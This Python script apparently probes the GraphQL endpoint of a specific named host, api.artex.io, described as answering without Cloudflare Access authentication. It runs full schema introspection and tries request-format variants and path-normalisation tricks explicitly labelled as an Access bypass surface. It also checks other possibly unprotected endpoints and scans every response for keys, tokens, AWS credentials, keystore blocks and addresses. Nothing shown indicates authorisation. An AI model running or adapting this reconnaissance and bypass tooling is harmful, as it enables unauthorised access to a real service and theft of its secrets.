#!/usr/bin/env python3
"""Intent 140755 round b — /graphql on api.artex.io answers without CF Access auth.
Introspect (read-only) and probe variations."""
import hashlib, json, os, re, time
from datetime import datetime, timezone
import arch_sweep_140226 as base

OUT_DIR = "results-140755b"
RAW_DIR = os.path.join(OUT_DIR, "raw")
os.makedirs(RAW_DIR, exist_ok=True)
base.OUT_DIR = OUT_DIR; base.RAW_DIR = RAW_DIR
base.RECORDS = []; base.REQUEST_COUNT = 0
base.HITS["keys"] = []; base.HITS["oracle_vars"] = []; base.HITS["tokens"] = []
base.HITS["oprefs"] = []; base.HITS["keystore_blocks"] = []; base.HITS["aws"] = []
base.HITS["addresses"] = []; base.HITS["key_candidates"] = set(); base.SEEN_KEYS = set()

def req(name, url, method="GET", headers=None, data=None, jsonbody=None, timeout=30, allow_redirects=False):
    rec = {"name": name, "url": url, "method": method, "status": None, "bytes": 0,
           "error": None, "headers": {}, "parsed": None}
    for attempt in range(2):
        try:
            base.REQUEST_COUNT += 1
            r = base.SESSION.request(method, url, headers=headers or {}, data=data,
                                     json=jsonbody, timeout=timeout, allow_redirects=allow_redirects)
            body = r.content
            rec["status"] = r.status_code; rec["bytes"] = len(body)
            rec["sha256"] = hashlib.sha256(body).hexdigest()
            rec["content_type"] = r.headers.get("content-type", "")
            rec["location"] = r.headers.get("location")
            rec["headers"] = {k.lower(): v[:400] for k, v in r.headers.items()
                              if k.lower() in ("location","content-type","server","allow","cf-ray",
                                               "access-control-allow-origin","access-control-allow-methods",
                                               "access-control-allow-headers","access-control-allow-credentials",
                                               "vary","x-powered-by","www-authenticate")}
            break
        except Exception as e:
            rec["error"] = f"{type(e).__name__}: {e}"[:240]; body = None
            if attempt == 0: time.sleep(2)
    if body is not None:
        fn = re.sub(r"[^A-Za-z0-9_.\-]", "_", name)[:100] + ".txt"
        with open(os.path.join(RAW_DIR, fn), "wb") as f: f.write(body[:2000000])
        text = body.decode("utf-8", "replace")
        rec["hits"] = base.scan_body(name, url, text)
        rec["_body"] = body
    base.RECORDS.append(rec)
    print(f"[{rec['status']}] {name} {rec['bytes']}b {rec['error'] or ''}", flush=True)
    time.sleep(0.25)
    return rec

GQL = "https://api.artex.io/graphql"
INTRO = ('query IntrospectionQuery { __schema { queryType { name } mutationType { name } subscriptionType { name } '
         'types { kind name description fields(includeDeprecated: true) { name description args { name description '
         'type { kind name ofType { kind name ofType { kind name ofType { kind name } } } } defaultValue } '
         'type { kind name ofType { kind name ofType { kind name ofType { kind name } } } } } '
         'inputFields { name description type { kind name ofType { kind name ofType { kind name } } } defaultValue } '
         'enumValues(includeDeprecated: true) { name description } possibleTypes { kind name } } '
         'directives { name description locations args { name description type { kind name ofType { kind name } } defaultValue } } } }')

def main():
    started = datetime.now(timezone.utc).isoformat()
    J = {"Content-Type": "application/json"}
    # baseline: simple query
    r = req("gql_post_typename", GQL, "POST", J, jsonbody={"query": "{ __typename }"})
    rec = r
    if rec.get("_body"):
        rec["parsed"] = {"head": rec["_body"].decode("utf-8", "replace")[:500]}
    # full introspection
    r = req("gql_introspection", GQL, "POST", J, jsonbody={"query": INTRO}, timeout=60)
    if r.get("_body"):
        try:
            jj = json.loads(r["_body"])
            sch = jj.get("data", {}).get("__schema", {}) if isinstance(jj, dict) else {}
            types = sch.get("types", [])
            qn = (sch.get("queryType") or {}).get("name")
            mn = (sch.get("mutationType") or {}).get("name")
            qfields = []
            for t in types:
                if t.get("name") == qn:
                    qfields = [(f.get("name"), [a.get("name") for a in (f.get("args") or [])]) for f in (t.get("fields") or [])]
            mfields = []
            for t in types:
                if t.get("name") == mn:
                    mfields = [f.get("name") for f in (t.get("fields") or [])]
            r["parsed"] = {"queryType": qn, "mutationType": mn, "type_count": len(types),
                           "query_fields": qfields[:120], "mutation_fields": mfields[:120],
                           "type_names": [t.get("name") for t in types][:400]}
        except Exception as e:
            r["parsed"] = {"json_err": repr(e)[:200], "head": r["_body"][:500].decode("utf-8", "replace")}
    # variations
    req("gql_get_query_noheader", GQL + "?query=" + "%7B__typename%7D", "GET", {"Accept": "application/json"})
    req("gql_get_query_preflight", GQL + "?query=" + "%7B__typename%7D", "GET",
        {"Accept": "application/json", "apollo-require-preflight": "true"})
    req("gql_get_opname_header", GQL + "?query=" + "%7B__typename%7D", "GET",
        {"Accept": "application/json", "x-apollo-operation-name": "Probe"})
    req("gql_post_appgraphql", GQL, "POST", {"Content-Type": "application/graphql"}, data=b"{ __typename }")
    req("gql_post_form", GQL, "POST", {"Content-Type": "application/x-www-form-urlencoded"}, data=b"query=%7B__typename%7D")
    req("gql_post_plain", GQL, "POST", {"Content-Type": "text/plain"}, data=b'{"query":"{__typename}"}')
    req("gql_options", GQL, "OPTIONS", {"Origin": "https://artex.io", "Access-Control-Request-Method": "POST"})
    req("gql_get_plain", GQL, "GET", {"Accept": "application/json"})
    # path variants (Access bypass surface)
    for p in ("/graphql/", "/api/graphql", "/v1/graphql", "//graphql", "/./graphql", "/graphql%2f",
              "/graphql?x=1", "/api/v1/graphql"):
        req("gqlpath_" + re.sub(r"[^A-Za-z0-9]", "_", p).strip("_"), "https://api.artex.io" + p,
            "POST", J, jsonbody={"query": "{ __typename }"})
    # other possible unprotected endpoints
    for p in ("/api/health", "/health", "/metrics", "/playground", "/graphql/schema", "/.well-known/apollo/server-health"):
        req("xpath_" + re.sub(r"[^A-Za-z0-9]", "_", p).strip("_"), "https://api.artex.io" + p,
            "GET", {"Accept": "application/json"})
    # POST to root and /api (are they Access-protected?)
    req("xpost_root", "https://api.artex.io/", "POST", J, jsonbody={"query": "{ __typename }"})
    req("xpost_api", "https://api.artex.io/api", "POST", J, jsonbody={"query": "{ __typename }"})

    for r in base.RECORDS:
        r.pop("_body", None)
    out = {"intent": 140755, "started": started, "finished": datetime.now(timezone.utc).isoformat(),
           "requests": base.REQUEST_COUNT, "records": base.RECORDS,
           "hits": {"keys": base.HITS["keys"], "oracle_vars": base.HITS["oracle_vars"][:200],
                    "tokens": base.HITS["tokens"][:200], "addresses": base.HITS["addresses"][:200]}}
    with open(os.path.join(OUT_DIR, "graphql-results-140755b.json"), "w") as f:
        json.dump(out, f, indent=1)
    lines = [f"INTENT 140755b graphql probe started={started} finished={out['finished']} requests={base.REQUEST_COUNT}"]
    for r in base.RECORDS:
        lines.append(f"{r.get('status')} | {r['name']} | {r.get('bytes')}b | {r.get('url')[:200]} | err={r.get('error')} | hdr={json.dumps(r.get('headers'))[:300]} | parsed={json.dumps(r.get('parsed'), ensure_ascii=False)[:2500] if r.get('parsed') else ''}")
    with open(os.path.join(OUT_DIR, "summary-140755b.txt"), "w") as f:
        f.write("\n".join(lines) + "\n")
    print("DONE", out["finished"], flush=True)

if __name__ == "__main__":
    main()
